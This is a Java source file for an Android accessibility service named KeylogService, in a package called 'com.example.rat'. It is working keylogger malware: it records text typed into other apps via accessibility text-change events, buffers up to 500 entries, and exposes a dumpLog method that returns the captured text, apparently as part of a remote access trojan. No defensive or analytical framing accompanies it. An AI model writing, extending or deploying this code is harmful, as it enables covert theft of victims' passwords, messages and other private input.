package com.example.rat;

import android.accessibilityservice.AccessibilityService;
import android.view.accessibility.AccessibilityEvent;
import java.util.ArrayList;
import java.util.List;

public class KeylogService extends AccessibilityService {
    private static final List<String> log = new ArrayList<>();

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event.getEventType() == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            if (event.getText() != null && !event.getText().isEmpty()) {
                String text = event.getText().get(0).toString();
                if (!text.isEmpty()) {
                    synchronized (log) {
                        log.add(text);
                        if (log.size() > 500) log.remove(0);
                    }
                }
            }
        }
    }

    public static String dumpLog() {
        synchronized (log) {
            StringBuilder sb = new StringBuilder();
            for (String s : log) sb.append(s).append("\n");
            return sb.toString();
        }
    }

    @Override public void onInterrupt() {}
}
